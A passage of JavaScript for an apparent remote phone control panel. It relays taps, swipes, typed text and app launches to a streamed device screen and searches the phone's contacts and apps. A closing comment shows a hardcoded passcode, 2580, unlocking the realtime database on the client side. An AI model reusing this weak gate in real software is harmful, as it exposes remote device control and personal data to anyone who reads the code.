      const dist = Math.hypot(dx, dy);
      if (dist < 8) return;

      const rect = start.rect;
      const clamp01 = (v) => Math.max(0, Math.min(1, v));
      const endXPct = clamp01((ev.clientX - rect.left) / rect.width);
      const endYPct = clamp01((ev.clientY - rect.top) / rect.height);

      state.swipeTrail = {
        startXPercent: start.startXPct,
        startYPercent: start.startYPct,
        endXPercent: Number(endXPct.toFixed(4)),
        endYPercent: Number(endYPct.toFixed(4)),
        startX: Math.round(start.startXPct * start.targetWidth),
        startY: Math.round(start.startYPct * start.targetHeight),
        endX: Math.round(endXPct * start.targetWidth),
        endY: Math.round(endYPct * start.targetHeight),
        active: true,
        at: start.at,
      };
      renderSwipeTrailLayer(state.swipeTrail);
    };

    viewport.addEventListener('pointerdown', (e) => {
      const stage = e.target.closest('#remote-screen-stage');
      if (!stage || !state.activeUid) return;
      const img = document.getElementById('remote-screen-image');
      const rect = (img || stage).getBoundingClientRect();
      if (!rect.width || !rect.height) return;

      try {
        stage.setPointerCapture(e.pointerId);
      } catch {
        // Ignore if pointer capture is unavailable
      }

      const clamp01 = (v) => Math.max(0, Math.min(1, v));
      const xPct = clamp01((e.clientX - rect.left) / rect.width);
      const yPct = clamp01((e.clientY - rect.top) / rect.height);
      const targetWidth = state.screenData?.width || img?.naturalWidth || 1080;
      const targetHeight = state.screenData?.height || img?.naturalHeight || 2400;
      const now = Date.now();

      if (state.markerClearTimer) {
        clearTimeout(state.markerClearTimer);
        state.markerClearTimer = null;
      }
      state.swipeTrail = null;
      state.lastTapMarker = {
        x: Math.round(xPct * targetWidth),
        y: Math.round(yPct * targetHeight),
        xPercent: Number(xPct.toFixed(4)),
        yPercent: Number(yPct.toFixed(4)),
        pressed: true,
        at: now,
      };
      renderTapDotLayer(state.lastTapMarker);

      screenPointerStart = {
        pointerId: e.pointerId,
        clientX: e.clientX,
        clientY: e.clientY,
        startXPct: Number(xPct.toFixed(4)),
        startYPct: Number(yPct.toFixed(4)),
        targetWidth,
        targetHeight,
        rect,
        at: now,
      };
    });

    viewport.addEventListener('pointermove', (e) => {
      if (!screenPointerStart || e.pointerId !== screenPointerStart.pointerId) return;
      latestMoveEvent = { clientX: e.clientX, clientY: e.clientY };
      if (!swipeRafId) {
        swipeRafId = requestAnimationFrame(flushSwipeMoveFrame);
      }
    });

    viewport.addEventListener('pointerup', (e) => {
      if (!screenPointerStart) return;
      const start = screenPointerStart;
      screenPointerStart = null;
      latestMoveEvent = null;
      if (swipeRafId) {
        cancelAnimationFrame(swipeRafId);
        swipeRafId = null;
      }

      const stage = document.getElementById('remote-screen-stage');
      if (!stage || !state.activeUid) return;
      try {
        if (stage.hasPointerCapture?.(e.pointerId)) {
          stage.releasePointerCapture(e.pointerId);
        }
      } catch {
        // Ignore
      }

      const img = document.getElementById('remote-screen-image');
      const rect = (img || stage).getBoundingClientRect();
      if (!rect.width || !rect.height) return;

      const targetWidth = state.screenData?.width || img?.naturalWidth || 1080;
      const targetHeight = state.screenData?.height || img?.naturalHeight || 2400;

      const clamp01 = (v) => Math.max(0, Math.min(1, v));
      const startXPct = clamp01((start.clientX - rect.left) / rect.width);
      const startYPct = clamp01((start.clientY - rect.top) / rect.height);
      const endXPct = clamp01((e.clientX - rect.left) / rect.width);
      const endYPct = clamp01((e.clientY - rect.top) / rect.height);

      const dx = e.clientX - start.clientX;
      const dy = e.clientY - start.clientY;
      const dist = Math.hypot(dx, dy);

      if (dist > 12) {
        const elapsedMs = Date.now() - start.at;
        const durationMs = Math.max(110, Math.min(420, elapsedMs));
        void sendScreenTapControl({
          action: 'swipe',
          startX: startXPct * targetWidth,
          startY: startYPct * targetHeight,
          endX: endXPct * targetWidth,
          endY: endYPct * targetHeight,
          startXPercent: startXPct,
          startYPercent: startYPct,
          endXPercent: endXPct,
          endYPercent: endYPct,
          durationMs,
          width: targetWidth,
          height: targetHeight,
        });
      } else {
        void sendScreenTapControl({
          action: 'tap',
          x: endXPct * targetWidth,
          y: endYPct * targetHeight,
          xPercent: endXPct,
          yPercent: endYPct,
          width: targetWidth,
          height: targetHeight,
        });
      }
    });

    viewport.addEventListener('pointercancel', () => {
      screenPointerStart = null;
      latestMoveEvent = null;
      if (swipeRafId) {
        cancelAnimationFrame(swipeRafId);
        swipeRafId = null;
      }
      clearScreenOverlayNow();
    });

    viewport.addEventListener('input', (e) => {
      const target = e.target;
      if (target.id === 'input-contact-search') {
        state.contactSearch = target.value;
        renderPhoneScreen();
      } else if (target.id === 'input-app-search') {
        state.appSearch = target.value;
        renderPhoneScreen();
      } else if (target.id === 'input-screen-delay-ms') {
        state.screenFrameConfigDirty = true;
        if (target.value !== '' && Number.isFinite(Number(target.value))) {
          state.screenFrameDelayMs = clampFrameDelayMs(target.value);
        }
      } else if (target.id === 'input-screen-quality') {
        state.screenFrameConfigDirty = true;
        if (target.value !== '' && Number.isFinite(Number(target.value))) {
          state.screenImageQuality = clampImageQuality(target.value);
        }
      }
    });

    viewport.addEventListener('submit', async (e) => {
      e.preventDefault();
      const form = e.target;
      if (form.id === 'form-screen-send-msg') {
        const input = document.getElementById('input-screen-msg');
        const textVal = cleanText(input?.value || '', 500);
        if (!textVal) return;
        if (input) input.value = '';
        void sendScreenTapControl({ action: 'text', text: textVal });
      } else if (form.id === 'form-screen-frame-config') {
        const delayInput = document.getElementById('input-screen-delay-ms');
        const qualInput = document.getElementById('input-screen-quality');
        const delayMs = delayInput?.value ?? state.screenFrameDelayMs;
        const quality = qualInput?.value ?? state.screenImageQuality;
        void sendScreenFrameConfig({ delayMs, quality });
      } else if (form.id === 'form-launch-app-pkg') {
        const input = document.getElementById('input-launch-pkg');
        const pkgVal = cleanText(input?.value || '', 160);
        if (!pkgVal) return;
        if (input) input.value = '';
        const matched = state.apps.find(
          (item) =>
            (item.packageName || '').toLowerCase() === pkgVal.toLowerCase() ||
            (item.name || '').toLowerCase() === pkgVal.toLowerCase()
        );
        void sendAppLaunchRequest({
          appName: matched?.name || pkgVal,
          packageName: matched?.packageName || pkgVal,
          appId: matched?.id || '',
        });
      }
    });
  }
}

// --- Boot: Lock screen gate first (unlocks RTDB on passcode 2580) ---
wireStaticListeners();
updateClocks();
renderViewStage();
